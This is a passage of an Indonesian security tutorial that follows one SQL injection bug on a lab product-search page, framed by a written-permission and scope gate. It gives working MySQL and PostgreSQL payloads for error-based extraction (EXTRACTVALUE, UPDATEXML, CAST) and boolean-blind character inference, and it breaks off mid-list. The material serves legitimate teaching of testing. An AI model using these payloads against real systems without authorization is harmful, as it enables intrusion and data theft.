# Injeksi SQL, Langkah demi Langkah: Satu Bug, dari Kecurigaan Pertama sampai Perbaikan yang Benar

*Anda di sini: Library ▸ Aplikasi Web ▸ Injeksi — naik ke [indeks Injeksi](README.id.md) · [cabang Web](../README.id.md) · [pintu depan Library](../../README.id.md)*
**Tingkat:** <kbd>Mendalami</kbd> — mengasumsikan fondasi batang (bab Library 01–03); setiap istilah baru tetap dijelaskan saat pertama kali dipakai.

```mermaid
flowchart LR
    A["Library"] --> B["Aplikasi Web"]
    B --> C["Injeksi"]
    C --> D["Injeksi SQL, Langkah demi Langkah"]
```


Bab ini mengikuti satu bug kecil di satu halaman biasa, dari "ada yang aneh di sini" sampai "ini perbaikannya, dan ini cara kami membuktikan perbaikan itu bekerja." Halamannya adalah pencarian produk: Anda mengetik nomor produk, situs menampilkan produk itu. Tidak ada yang dramatis. Namun di baliknya, situs itu sedang mengajukan pertanyaan kepada basis datanya — dan cara situs menyusun pertanyaan itulah yang menentukan apakah seorang pengunjung bisa diam-diam menulis ulang pertanyaannya sendiri. Di akhir bab, Anda akan memahami, dari sudut pandang basis data itu sendiri, bagaimana penulisan ulang itu terjadi, bagaimana seorang penguji yang cermat menemukannya tanpa menimbulkan kerusakan, bagaimana mereka mencari tahu apa yang bersedia diungkapkan oleh basis data, bagaimana bug yang sama muncul ketika Anda membaca kode alih-alih mengutak-atik situs, dan bagaimana bug itu diperbaiki dengan benar — bukan ditambal, melainkan diperbaiki.

> [!NOTE]
> **Sekilas:** Satu halaman pencarian produk menempelkan teks pengunjung ke dalam kalimat SQL — bab ini membuktikannya dengan satu tanda kutip, orakel benar/salah, dan kanal kesalahan, boolean, dan waktu, menemukan pola yang sama dalam kode, dan memperbaikinya dengan memisahkan kalimat dari nilai.
> - Pembuktian dimulai dengan garis dasar, satu tanda kutip, dan pasangan benar/salah yang mengubah halaman menjadi orakel.
> - Kanal: kesalahan membacakan nilai dengan suara keras; kanal boolean dan waktu menjawab satu bit dalam satu waktu; UNION mengembalikan seluruh baris.
> - Perbaikannya adalah parameterisasi — tata bahasa ditetapkan sebelum nilai tiba — dibuktikan dengan uji ulang yang memutar ulang setiap penyelidikan.


**Sebelum mulai:** Anda perlu fondasi batang terlebih dahulu — [01 · Cara kerja web](../../01-foundations-how-the-web-works.id.md) serta bab 02 dan 03 di folder akar Library yang sama, yang membahas bagaimana permintaan peramban mencapai server dan kembali sebagai respons. Jika kata-kata seperti "permintaan", "parameter", dan "server" masih terasa goyah, naiklah ke batang dulu; bab ini dibangun di atas ide-ide itu dan menjelaskan semua yang lebih baru saat istilah itu muncul. Anda juga memerlukan satu hal yang sama sekali bukan pengetahuan: izin. Semua isi bab ini ditulis untuk sistem yang Anda miliki sendiri atau sistem yang secara eksplisit Anda diizinkan untuk mengujinya, dengan izin yang dicatat tertulis sebelum penyelidikan pertama dikirim. Gerbang itu bukan hiasan, dan bagian pertama di bawah ini menjelaskan persis maksudnya.

**Referensi lengkap:** bab ini adalah panduan berjalan; referensi lengkap dan padat yang menjadi sumbernya — setiap mesin, setiap kanal, setiap kasus tepi — adalah berkas skill: [Arsenal/web/offensive-sqli/SKILL.md](../../../Arsenal/web/offensive-sqli/SKILL.md). Ketika bab ini menyederhanakan rute, skill itulah tempat peta lengkapnya berada.

## Pertama, gerbang izin — dengan kata-kata sederhana

> **Ide besar:** Pengujian terhitung sebagai pengujian hanya bila seseorang yang berhak berkata ya telah berkata ya, secara tertulis, tentang sistem tertentu, untuk jendela waktu tertentu.

Sebelum teknik apa pun, ada satu aturan yang menentukan apakah teknik itu adalah pengujian atau pelanggaran.

> [!CAUTION]
> **Gerbangnya:** Pengujian, dalam arti yang dipakai di sini, berarti: seseorang yang berhak mengatakan ya telah mengatakan ya, secara tertulis, tentang sistem tertentu, untuk jangka waktu tertentu, dan Anda bekerja di dalam apa yang mereka katakan.

Catatan tertulis itu — yang oleh skill buku ini disebut <mark>catatan ruang lingkup</mark> (scope record) — mencatat, minimal:

| Field | What to record |
|---|---|
| Target | Hostnames, base URLs, applications, and API versions in scope |
| Scope | Included paths, parameters, accounts, tenants, and environments |
| Exclusions | Endpoints, data sets, third parties, and actions explicitly out of scope |
| Permission | Engagement name, authorizer, date window, and rules of engagement reference |
| Accounts | Test accounts, roles, and tenant IDs supplied for the assessment |
| Data limits | Maximum rows, proof depth, and prohibited data categories |
| Rate limits | Request-rate ceiling, concurrency ceiling, and quiet hours if any |
| Stop conditions | Errors, latency, lockouts, or business impact that require pausing |
| Contacts | Technical and escalation contacts for suspected impact |

Mengapa begitu banyak administrasi untuk sesuatu yang tampaknya hanya mengetik tanda kutip ke dalam sebuah kotak?

Karena perbedaan antara uji keamanan dan sebuah insiden jarang terletak pada ketikannya. Perbedaannya adalah apakah ada yang menyetujuinya, dan apakah Anda berhenti pada kedalaman yang disepakati.

Aturan kerja yang mengikuti gerbang itu, dalam bahasa sehari-hari:

- Uji hanya sistem, akun, dan data yang disebutkan dalam catatan. Tidak ada yang lain, bahkan bukan sekadar "untuk memastikan".
- Utamakan sistem staging atau tenant uji khusus — salinan atau area bermain yang berperilaku seperti aslinya — bila ia mencerminkan logika produksi.
- Gunakan catatan uji milik Anda terlebih dahulu. Jika sebuah pembuktian benar-benar memerlukan data, gunakan sampel terkecil yang membuktikan maksudnya.
- Jangan pernah menjalankan pernyataan yang merusak. Tidak ada penghapusan tabel, pemotongan, penghapusan, pembaruan, atau penyisipan terhadap data produksi nyata sebagai cara membuktikan sesuatu.
- Jangan pernah menganggap ekstraksi massal, pembuangan kredensial, atau membaca dan menulis berkas di host basis data sebagai langkah bawaan. Jika sebuah penugasan pernah mengizinkan pembuktian yang lebih dalam, izin itu dicatat secara terpisah, sebelum hal itu terjadi.
- Hormati ketersediaan. Jika pengujian waktu mulai memperlambat sistem bagi orang lain, berhenti dan laporkan apa yang Anda amati alih-alih memaksakan diri.
- Jika sebuah sistem di luar ruang lingkup yang disepakati menjawab sebuah penyelidikan, berhenti, simpan buktinya, dan beri tahu pemberi izin sebelum melakukan apa pun lagi.
- Jika Anda tanpa sengaja menemukan data pribadi nyata, perlakukan sebagai data sensitif: ambil sesedikit mungkin, samarkan dalam laporan, dan tangani menurut aturan data penugasan.

Ingat aturan-aturan itu dalam setiap langkah di bawah ini. Itulah sebabnya kisah berikut ini berhenti, berulang kali, pada <mark>kedalaman pembuktian</mark> — demonstrasi terkecil yang menyelesaikan pertanyaan — alih-alih berkelana lebih jauh hanya karena bisa.

## Satu ide yang menjadi tumpuan semua hal lain

> **Ide besar:** Seluruh bab ini adalah variasi dari satu pertanyaan: siapa yang boleh menulis kalimat itu?

Dari fondasi, Anda sudah mengetahui bentuk sebuah kunjungan: peramban Anda mengirim permintaan, program server membacanya, melakukan suatu pekerjaan, dan mengirim respons kembali.

Ide penopang untuk bab ini adalah di mana "pekerjaan" itu terjadi pada kebanyakan situs nyata: di dalam sebuah *basis data*.

Basis data, secara sederhana, adalah ingatan server yang terorganisasi. Produk, pengguna, pesanan, dan pengaturan tinggal di sana dalam tabel — bayangkan tabel sebagai lembar kerja (spreadsheet) dengan kolom-kolom bernama dan satu baris untuk setiap item. Ketika halaman produk perlu menampilkan produk nomor 1, program server belum mengetahui produk itu. Ia *meminta* kepada basis data.

Permintaan itu dilakukan dalam bahasa bernama SQL (Structured Query Language). Anda tidak perlu fasih berbahasa SQL untuk bab ini; setiap pernyataan diterjemahkan saat muncul. Anda hanya perlu melihat bahwa sebuah pernyataan SQL adalah kalimat yang diterima basis data secara harfiah dan dipatuhi persis seperti tertulis.

Inilah jenis kalimat yang dibutuhkan halaman produk kita, dalam kata-kata terlebih dahulu:

> "Dari tabel produk, beri saya semua kolom dari baris yang nomor produknya 1."

Dan inilah kalimat yang sama dalam SQL:

```sql
SELECT * FROM products WHERE id = 1;
```

Baca dari kiri ke kanan: `SELECT *` berarti "beri saya semua kolom", `FROM products` menamai tabelnya, dan `WHERE id = 1` adalah syaratnya — hanya baris yang kolom `id`-nya sama dengan 1.

> Seluruh bab ini adalah variasi dari satu pertanyaan: *siapa yang boleh menulis kalimat itu?* Jika jawabannya "hanya sang pemrogram", halaman itu aman. Jika ketikan seorang pengunjung bisa menjadi bagian dari kalimat itu, pengunjung tersebut, dalam cara yang kecil tetapi nyata, ikut menulis instruksi kepada basis data. Keikutsertaan menulis itulah injeksi SQL.

## Pola yang rentan, dilihat dari kursi basis data

> **Ide besar:** Basis data mematuhi kalimat yang benar-benar diterimanya — ia tidak bisa membedakan karakter mana yang data dan mana yang tata bahasa.

Duduklah, sejenak, di tempat basis data duduk.

Basis data menerima sebuah kalimat SQL yang sudah jadi. Ia tidak menerima niat sang pemrogram. Ia tidak tahu karakter mana yang diketik pengunjung dan mana yang ditulis pengembang berbulan-bulan lalu. Ia mengurai — membaca dan menafsirkan — seluruh kalimat sebagai satu kesatuan bahasa, dan ia mematuhi kalimat yang benar-benar diterimanya.

Sekarang perhatikan bagaimana halaman kita menyusun kalimatnya dengan cara yang tidak aman.

Sang pemrogram ingin nomor produk berasal dari permintaan. Permintaan membawanya sebagai <mark>parameter</mark> — nilai bernama yang ikut serta dalam permintaan, di sini terlihat di alamat itu sendiri sebagai `id=1`. Kebiasaan yang tidak aman, yang ditemukan dalam kode nyata di setiap era pemrograman web, adalah menyusun kalimat SQL dengan menempelkan teks: mengambil potongan SQL yang tetap, menempelkan nilai pengunjung di tengahnya, lalu menambahkan sisanya.

Dalam kata-kata, program melakukan ini:

> "Ambil teks `SELECT * FROM products WHERE id = '` — lalu tempelkan apa pun yang dikirim pengunjung sebagai `id` — lalu tempelkan tanda `'` penutup."

Ketika pengunjung mengirim nilai jujur `1`, kalimat yang ditempel itu adalah kalimat yang Anda lihat di atas, dan hidup berjalan normal.

Namun perhatikan apa yang tidak bisa dilakukan tempelan itu: ia tidak bisa membedakan *data* (nilai yang menjadi pokok pembicaraan kalimat) dari *kode* (tata bahasa kalimat itu sendiri — kata kunci, tanda kutip, dan operatornya). Dalam teks yang sudah jadi, tidak ada pagar di antara keduanya. Tanda kutip yang diketik pengunjung adalah karakter yang sama dengan tanda kutip yang dipakai pemrogram untuk membuka dan menutup nilai.

Jadi ketika pengunjung mengirim nilai yang mengandung tanda kutip, basis data tidak berpikir "pengunjung mengetik tanda baca yang nyasar." Ia berpikir bahwa string — potongan teks yang diapit kutip — telah *berakhir*, karena itulah arti tanda kutip dalam tata bahasanya. Apa pun yang mengikuti tanda kutip itu dibaca sebagai tata bahasa lanjutan: syarat tambahan, instruksi tambahan.

Itulah keseluruhan kerentanannya, dinyatakan dengan gamblang:

- Program menyusun kalimat dengan menempelkan teks yang tidak tepercaya ke dalamnya.
- Basis data mematuhi kalimat yang diterimanya, beserta seluruh tata bahasanya.
- Oleh karena itu pengunjung bisa mengubah apa yang *dilakukan* kalimat itu, bukan hanya apa yang menjadi *pokok pembicaraannya*.

```diff
- Basis data tahu karakter mana yang diketik pengunjung dan memperlakukannya sebagai data
+ Basis data menerima satu kalimat utuh dan mematuhi tata bahasanya, siapa pun yang mengetik karakternya
```


> [!TIP]
> Pegang terus sudut pandang basis data itu. Setiap langkah penemuan di bawah ini hanyalah seorang penguji yang bertanya, dengan sopan dan dalam kenaikan yang kecil-kecil: "Apakah teks saya diperlakukan sebagai data, atau sebagian darinya dibaca sebagai tata bahasa?"

```mermaid
flowchart TD
    A["1 · Petakan permukaan, ambil garis dasar"]
    B["2 · Penyelidikan pertama: satu tanda kutip"]
    C["3 · Benar dan salah: bangun orakel"]
    D["4 · Kanal kesalahan: basis data mengeluh"]
    E["5 · Kanal boolean: jawaban dalam perilaku"]
    F["6 · Kanal waktu: jawaban dalam penundaan"]
    G["7 · UNION: minta seluruh baris"]
    H["8 · Temukan dengan membaca kode"]
    I["9 · Perbaikan yang benar"]
    J["10 · Uji ulang: buktikan perbaikan"]
    A --> B
    B --> C
    C --> D
    C --> E
    C --> F
    D --> G
    E --> G
    F --> G
    G --> H
    H --> I
    I --> J
```

## Langkah 1 — Petakan permukaan dan ambil garis dasar yang bersih

> **Ide besar:** Perubahan hanya terlihat terhadap keadaan normal yang tercatat — tanpa garis dasar, setiap pengamatan adalah tebakan tentang wujud normal.

Pengujian yang baik dimulai dengan membosankan, dengan sengaja.

Sang operator — penguji berwenang yang bekerja mengikuti kisah ini — pertama-tama menyusuri aplikasi sebagaimana pengunjung biasa, dan mencatat setiap tempat di mana situs membaca atau menulis data tersimpan: kotak pencarian, halaman detail, daftar, filter, kendali urutan, penomoran halaman, ekspor, impor, formulir masuk, dan halaman laporan.

Untuk setiap tempat, mereka mencatat setiap <mark>vektor masukan</mark>: setiap rute yang dapat dilalui nilai pengunjung — string kueri di alamat, kolom formulir, kolom JSON (nilai di dalam format teks terstruktur yang dipakai API), header dan cookie (label kecil yang dilampirkan peramban pada permintaan), dan segmen jalur (potongan alamat itu sendiri).

Untuk setiap masukan mereka mencatat jenis nilai yang diharapkannya: bilangan bulat, kode pendek, tanggal, pilihan dari daftar tetap, atau teks bebas. Dan — ini bagian yang dilewati pemula dan tidak pernah dilewati profesional — mereka menangkap sebuah <mark>garis dasar</mark> (baseline): satu permintaan yang bersih dan jujur beserta respons lengkapnya, dicatat dengan kode status, panjang, waktu, dan penanda kunci di dalam isinya.

> [!TIP]
> Mengapa garis dasar penting, alasannya sederhana. Setiap klaim selanjutnya dalam kisah ini adalah perbandingan: "responsnya *berubah* ketika saya mengubah satu hal." Perubahan hanya terlihat terhadap keadaan normal yang tercatat. Tanpa garis dasar, setiap pengamatan adalah tebakan tentang seperti apa keadaan normalnya.

Sang operator juga membentuk tebakan awal yang rendah hati tentang <mark>mesin basis data</mark> mana — perangkat lunak basis data dari vendor mana, seperti MySQL, PostgreSQL, Microsoft SQL Server, Oracle, atau SQLite — yang berada di belakang halaman, berdasarkan header, halaman kesalahan, dan sinyal teknologi. Tebakan diberi label tebakan. Mesin-mesin berbeda dalam rincian tata bahasa, dan langkah-langkah berikutnya akan membenarkan atau mengoreksi tebakan ini; tidak ada yang dibangun di atasnya untuk saat ini.

> [!TIP]
> Prioritas, pada tahap ini, bersifat praktis: halaman tanpa autentikasi sebelum halaman yang memerlukan masuk, pencarian ID sederhana dan pencarian sebelum sudut pelaporan yang jarang dipakai, dan masukan yang tampak diperiksa longgar sebelum masukan yang tampak bertipe kuat.

Kisah kita kini menyempit ke satu halaman yang kita ikuti sepanjang bab: pencarian produk, yang permintaan jujurnya tampak seperti ini:

```http
GET /product?id=1 HTTP/1.1
Host: sqli-lab.local
```

Respons garis dasar menampilkan produk itu. Status normal, panjang dicatat, waktu dicatat. Sang operator menulis semuanya. Sekarang — dan hanya sekarang — sesuatu yang tidak biasa dikirim.

## Langkah 2 — Penyelidikan pertama: satu tanda kutip, dan apa yang bisa dikatakannya kepada Anda

> **Ide besar:** Satu kesalahan adalah petunjuk, bukan temuan — setiap penyelidikan baru menyingkirkan satu penjelasan yang tak berdosa.

Penyelidikan pertama hampir memalukan kecilnya: satu tanda kutip, <kbd>'</kbd>.

```http
GET /product?id=1' HTTP/1.1
Host: sqli-lab.local
```

Mengapa tanda kutip? Karena kursi basis data tadi. Jika nilai pengunjung ditempelkan di dalam string yang diapit kutip dalam kalimat SQL, satu tanda kutip tambahan mengakhiri string itu lebih awal dan meninggalkan sisa kalimat dalam keadaan tata bahasa yang rusak — kalimat tak selesai yang harus dikeluhkan basis data. Jika, sebaliknya, nilai itu ditangani dengan aman sebagai data murni, tanda kutip hanyalah karakter ganjil dalam nomor produk, dan halaman berperilaku sesuai itu.

Pada halaman dalam kisah kita, jawabannya kembali sebagai sebuah kesalahan — dan bukan sembarang kesalahan. Responsnya membawa keluhan basis data itu sendiri:

> `You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version`

Kalimat itu adalah sidik jari. Ia unik bagi keluarga basis data MySQL (MySQL dan kerabat dekatnya MariaDB). Dalam satu langkah, sang operator mempelajari dua hal: masukan itu sangat mungkin mencapai kalimat SQL sebagai tata bahasa, dan mesin di sisi lain kemungkinan besar adalah MySQL.

> [!WARNING]
> Namun perhatikan kedisiplinannya. Satu kesalahan adalah *petunjuk*, bukan temuan. Halaman kesalahan bisa ditiru, masukan bisa ditolak karena alasan yang tidak terkait, dan satu respons 500 tidak membuktikan apa pun dengan sendirinya. Skill yang diikuti bab ini tegas soal itu: peringatan pemindai saja adalah petunjuk, bukan temuan. Jadi sang operator terus mengajukan pertanyaan yang lebih kecil dan lebih tajam.

```diff
- Peringatan pemindai atau satu kesalahan 500 saja membuktikan temuan injeksi
+ Petunjuk menjadi temuan hanya bila penyelidikan seimbang menyingkirkan penjelasan yang tak berdosa
```


Penyelidikan berikutnya adalah penyelidikan <mark>seimbang</mark> — masukan yang dirancang untuk memulihkan tata bahasa kalimat jika tanda kutip itu benar-benar merusaknya:

- Tanda kutip diikuti urutan komentar, yang memberi tahu basis data "abaikan sisa baris ini", merapikan potongan yang tertinggal.
- Pasangan tanda kutip ganda, yang dalam tata bahasa SQL bisa berarti "tanda kutip di dalam string" alih-alih "string berakhir di sini".

Jika tanda kutip tunggal merusak halaman tetapi bentuk seimbang memulihkan perilaku normal, penjelasan "aplikasi memang tidak menyukai tanda kutip" menjadi lebih lemah dan penjelasan "teks saya memasuki tata bahasa" menjadi lebih kuat. Itulah arti pengujian diferensial yang cermat: setiap permintaan baru menyingkirkan satu penjelasan tak berdosa.

Dalam konteks numerik — parameter seperti milik kita, yang mengharapkan angka dan mungkin tidak diapit kutip sama sekali — penyelidikan yang setara adalah aritmetika. Kirim nilainya sendiri; lalu kirim ekspresi yang *bernilai sama* dengan nilai itu; lalu kirim ekspresi yang bernilai berbeda. Jika halaman mengembalikan produk yang sama untuk dua yang pertama dan hasil yang berbeda (atau kosong) untuk yang ketiga, basis data sedang melakukan perhitungan atas teks pengunjung. Data tidak dievaluasi. Tata bahasa-lah yang dievaluasi.

Satu masukan berubah dalam satu waktu. Metode, header, sesi, dan setiap masukan lain tetap konstan, sehingga setiap perbedaan dapat disalahkan pada satu hal yang berubah itu. Setiap anomali dicatat dengan permintaan persisnya — termasuk yang muncul sesekali, yang sering berarti situs dilayani oleh beberapa mesin dan hanya sebagian yang berperilaku demikian.

## Langkah 3 — Benar dan salah: mengajari halaman menjawab ya atau tidak

> **Ide besar:** Halaman menjadi orakel ketika baris muncul tepat saat syarat Anda benar dan lenyap tepat saat syarat itu salah.

Pasangan penyelidikan terpenting di seluruh bab ini tidak mengandung kesalahan sama sekali.

Sang operator menambahkan syarat yang selalu benar, lalu bentuk yang sama dengan syarat yang selalu salah. Pada halaman MySQL kita, satu versi yang elegan memakai <mark>komentar versi</mark> — potongan tata bahasa yang hanya dijalankan MySQL, ditulis `/*!50000 ... */`, yang isinya berjalan hanya pada MySQL versi 5.0.0 ke atas dan diperlakukan sebagai komentar biasa oleh setiap mesin lain:

```http
GET /product?id=1/*!50000%20AND%201=1*/ HTTP/1.1
Host: sqli-lab.local
```

Diharapkan: baris produk normal kembali, karena komentar versi itu dijalankan dan syaratnya benar. Mengganti `1=1` dengan `1=2` seharusnya menghilangkan baris itu.

Berhentilah sejenak pada mengapa pasangan ini adalah bukti yang lebih kuat daripada kesalahan tadi.

Teks kesalahan bisa dipalsukan oleh halaman kesalahan khusus. Komentar versi tidak bisa: tidak ada mesin lain yang menjalankannya, dan tidak ada aturan validasi masukan yang tak berdosa menghasilkan "baris muncul tepat ketika syaratnya benar dan lenyap tepat ketika syaratnya salah, melalui konstruksi khusus MySQL." Halaman itu telah menjadi sebuah <mark>orakel</mark> — sumber yang menjawab pertanyaan ya/tidak — dan jawabannya dikendalikan oleh syarat sang penguji.

Inilah juga saat sang operator mulai memakai kosakata <mark>kanal</mark>: rute kembalinya informasi.

- Kanal **<mark>in-band</mark>** mengembalikan jawaban dalam respons normal — entah sebagai pesan kesalahan atau sebagai data yang ditampilkan di halaman.
- Kanal **<mark>buta</mark>** (blind) tidak mengembalikan data dan tidak pula kesalahan, hanya perbedaan: respons ini versus respons itu, atau cepat versus lambat.
- Kanal **<mark>out-of-band</mark>** membuat basis data itu sendiri menjangkau keluar ke infrastruktur yang dikendalikan penguji, seperti server pendengar yang mencatat sebuah pencarian.

Sebelum mengklaim kanal apa pun, sang operator memastikannya dengan benar:

1. Reproduksi anomali itu setidaknya dua kali.
2. Jalankan <mark>kontrol negatif</mark>: masukan tak berbahaya dengan bentuk dan panjang serupa tidak boleh menghasilkan sinyal itu. Jika segala sesuatu menghasilkan sinyal, sinyal itu tidak berarti apa-apa.
3. Jalankan *kontrol berjenjang* bila memungkinkan: dua syarat benar yang berbeda dan dua syarat salah yang berbeda seharusnya terurut secara konsisten.
4. Putuskan pembuktian minimum yang dibutuhkan laporan — dan berhenti mengembangkan begitu pembuktian itu stabil.

Poin terakhir itu adalah gerbang izin yang berbicara lagi. Tujuannya adalah temuan yang lengkap, dan temuan lengkap adalah ketika titik injeksi, konteks, kanal, mesin, dan perbedaan yang dapat direproduksi semuanya tercatat. Bukan "segala sesuatu yang mungkin bisa diserahkan oleh basis data." Keduanya adalah tujuan yang berbeda, dan hanya yang pertama yang diizinkan.

```mermaid
flowchart TD
    A["Kirim syarat yang Anda kendalikan"]
    B{"Apakah barisnya muncul?"}
    C["Syarat terbaca benar"]
    D["Syarat terbaca salah"]
    E["Buat syarat itu bertanya tentang satu nilai yang tak terlihat"]
    F["Catat jawabannya, bagi dua rentangnya, tanya lagi"]
    A --> B
    B -->|"ya"| C
    B -->|"tidak"| D
    C --> E
    D --> E
    E --> F
    F -->|"rentang belum tertutup"| A
```


## Langkah 4 — Ketika basis data mengeluh dengan suara keras: penalaran berbasis kesalahan

> **Ide besar:** Tulis tata bahasa yang sengaja menyebabkan kesalahan, dan basis data akan membacakan nilai yang Anda tanyakan dengan suara keras sambil mengeluh.

Sebagian aplikasi memudahkan pekerjaan penguji dengan menampilkan pesan kesalahan basis data kepada pengunjung. Itu sendiri adalah cacat desain yang patut dilaporkan — rincian kesalahan seharusnya berada di log server, bukan di respons — tetapi selagi ia ada, ia adalah sebuah kanal, dan memikirkannya mengajarkan kepada Anda bagaimana ekstraksi sebenarnya bekerja.

Penalarannya berjalan seperti ini. Jika teks saya menjadi tata bahasa, maka saya bisa menulis tata bahasa yang dengan sengaja menyebabkan kesalahan — dan, dengan cerdik, kesalahan yang *pesannya menyertakan nilai yang saya pilih untuk ditanyakan*. Basis data kemudian membacakan nilai itu dengan suara keras sambil mengeluh.

Pada MySQL, wahana klasiknya adalah fungsi yang mengharapkan jenis masukan tertentu — jalur XML, dalam hal ini — dan menyatakan keberatan, dengan menyebut namanya, terhadap apa yang ditemukannya. `EXTRACTVALUE` menerima sebuah nilai dan ekspresi jalur XML; jika jalurnya cacat bentuk, pesan kesalahan mengutip jalur yang cacat itu. Jadi sang operator menyusun jalur yang mengandung jawaban atas sebuah pertanyaan:

```sql
1 AND EXTRACTVALUE(1, CONCAT(0x7e, VERSION(), 0x7e))
```

Terjemahkan potongan-potongannya. `VERSION()` meminta basis data menyebutkan string versinya sendiri. `CONCAT(...)` menempelkan potongan-potongan teks menjadi satu; `0x7e` adalah karakter `~` yang ditulis sebagai bilangan heksadesimal — penanda yang dipilih karena heksadesimal menghindari masalah penghindaran tanda kutip dalam konteks yang sudah penuh tanda kutip. Seluruh ekspresi itu berkata: "susun jalur yang terdiri dari tilde, versi, dan tilde lain, dan serahkan kepada fungsi yang akan menolaknya."

Mesin memunculkan kesalahan seperti `XPATH syntax error: '~8.0.36~'` — dan di sana, di antara tanda-tanda tilde, duduklah string versinya. Sang penguji mengajukan pertanyaan dan keluhan itu membawa jawabannya.

Fungsi saudaranya melakukan pekerjaan yang sama melalui pintu berbeda, yang penting ketika filter memblokir satu nama fungsi tetapi tidak yang lain:

```sql
1 AND UPDATEXML(1, CONCAT(0x7e, (SELECT DATABASE()), 0x7e), 1)
```

Kali ini nilai yang diselundupkan ke dalam kesalahan adalah `DATABASE()` — nama basis data yang sedang dipakai halaman. Wahana ketiga memakai sepasang fungsi yang dimaksudkan untuk membandingkan pengidentifikasi replikasi, yang menolak teks biasa dan mengutipnya saat melakukan itu:

```sql
1 AND GTID_SUBSET(CONCAT(0x7e, VERSION(), 0x7e), 1)
```

Dan trik yang lebih tua, yang masih ditemukan pada instalasi berumur panjang, memaksa luapan aritmetika yang kesalahannya membocorkan hasil subkueri:

```sql
1 AND EXP(~(SELECT * FROM (SELECT VERSION())x))
```

Pada MySQL modern yang terakhir itu mengembalikan kesalahan bersih tanpa nilai — yang dicatat sang operator sebagai *informasi versi*, bukan kegagalan: "pintu ini tertutup pada versi mesin ini" adalah fakta yang patut dimiliki.

Aturan kerja untuk kanal ini, masing-masing dengan alasannya:

- **Batasi nilainya.** Pesan kesalahan terpotong — berhenti setelah panjang tetap. Ekstrak sepotong, misalnya dengan `SUBSTRING(VERSION(),1,31)`, agar pembuktian muat di dalam bagian pesan yang terlihat alih-alih terpotong diam-diam.
- **Pelajari panjangnya terlebih dahulu.** Tanyakan berapa panjang nilainya sebelum menanyakan karakter-karakternya, agar bacaan yang terpotong tidak pernah disangka sebagai nilai utuh.
- **Satu fungsi per permintaan.** Jika dua trik kesalahan menumpang dalam satu permintaan dan halaman mengalami kesalahan, Anda tidak bisa tahu mana yang bekerja.
- **Catat kesalahan lengkap, kata per kata, termasuk nomornya.** Kesalahan MySQL 1064 adalah sintaksis, 1146 adalah tabel yang hilang, 1045 adalah akses ditolak, 1241 adalah ketidaksesuaian bentuk antar-operan. Nomor itu adalah bukti yang bisa ditindaklanjuti pengembang; parafrase bukan bukti.

Dua batas jujur termasuk di sini. Pertama, mesin lain berbicara secara berbeda: PostgreSQL, misalnya, tidak punya trik `EXTRACTVALUE`, tetapi pengetikan ketatnya memberikan sepupu dari ide yang sama — memaksa nilai masuk ke tipe yang tidak bisa menampungnya membuat kesalahan mengutip nilai itu:

```sql
1 AND 1=CAST((SELECT VERSION()) AS int)
```

Balasannya — `invalid input syntax for type integer: "PostgreSQL 15.4 on x86_64-pc-linux-gnu..."` — sekali lagi membacakan nilai dengan suara keras di dalam sebuah keluhan. Kedua, aplikasi dapat menyembunyikan teks kesalahan di balik halaman kesalahan khusus sambil mempertahankan perbedaan status dan panjang. Itu tidak mengakhiri kisah; ia menurunkan kanal dari berbasis kesalahan menjadi buta, yang menjadi tujuan kita berikutnya.

> [!IMPORTANT]
> Dan perhatikan apa yang diekstrak sang operator: string versi dan nama basis data. *Metadata* — fakta tentang sistem, bukan isi sistem. Kesederhanaan itu disengaja dan menjadi standar untuk seluruh bab.

## Langkah 5 — Ketika halaman tidak mengatakan apa-apa: penalaran buta boolean

> **Ide besar:** Anda tidak pernah melihat nilainya sendiri — hanya bayangan yang ditimbulkannya pada perilaku halaman, satu bit dalam satu waktu.

Sekarang bayangkan pesan kesalahan dimatikan. Halaman entah menampilkan produk atau tidak menampilkan apa-apa, dan hanya itu yang Anda dapatkan. Tidak ada data yang kembali secara langsung, tidak ada keluhan yang menjelaskan dirinya.

Masih bisakah pertanyaan dijawab? Ya — satu bit dalam satu waktu, dengan memperhatikan perilaku mana dari dua perilaku yang dipilih halaman. Inilah injeksi <mark>buta boolean</mark>: "boolean" karena setiap jawaban benar-atau-salah, "buta" karena Anda tidak pernah melihat nilainya sendiri, hanya bayangan yang ditimbulkannya pada perilaku halaman.

Pemikirannya adalah inti dari langkah ini, jadi pelan-pelanlah.

Anda sudah memiliki orakel dari Langkah 3: syarat yang Anda kendalikan menentukan apakah baris itu muncul. Sekarang buat syarat itu *tentang nilai yang tidak bisa Anda lihat*. Misalnya: "syaratnya benar tepat ketika karakter pertama nama basis data memiliki kode karakter lebih besar dari 64." Kode karakter hanyalah nomor yang diberikan kepada karakter — skemanya disebut ASCII — sehingga setiap karakter dapat diburu dengan mengajukan pertanyaan lebih-besar-dari.

Terhadap mesin target lab, pertanyaan-pertanyaannya tampak seperti ini:

```sql
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 64
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 96
1 AND ASCII(SUBSTRING((SELECT DATABASE()),1,1)) > 112
```

`SUBSTRING(...,1,1)` mengambil karakter pertama; `ASCII(...)` mengubahnya menjadi kodenya; perbandingan menanyakan apakah kode itu di atas ambang tertentu. Setiap jawaban membagi dua rentang yang tersisa. Tujuh perbandingan memastikan karakter tercetak mana pun — rentang tercetak adalah 95 nilai, dan 2⁷ adalah 128 — itulah sebabnya ini disebut <mark>pencarian biner</mark>: Anda tidak menebak huruf, Anda memotong rentang angka menjadi dua, berulang-ulang.

Sebelum memburu karakter, sang operator memburu panjangnya dengan cara yang sama, agar pekerjaan terbatas dan terencana:

```sql
1 AND LENGTH((SELECT DATABASE())) > 8
1 AND LENGTH((SELECT DATABASE())) > 4
1 AND LENGTH((SELECT DATABASE())) > 6
```

Ada gaya perburuan kedua, yang patut dipahami karena ia gagal dengan lebih anggun. Alih-alih mencari rentang, tanyakan setiap *bit* — setiap digit 0-atau-1 — dari kode karakter, menggunakan operator bitwise AND `&`, yang menguji apakah bit tertentu menyala:

```sql
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 1) = 1
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 2) = 2
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 4) = 4
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 8) = 8
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 16) = 16
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 32) = 32
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 64) = 64
1 AND (ASCII(SUBSTRING((SELECT DATABASE()),1,1)) & 128) = 128
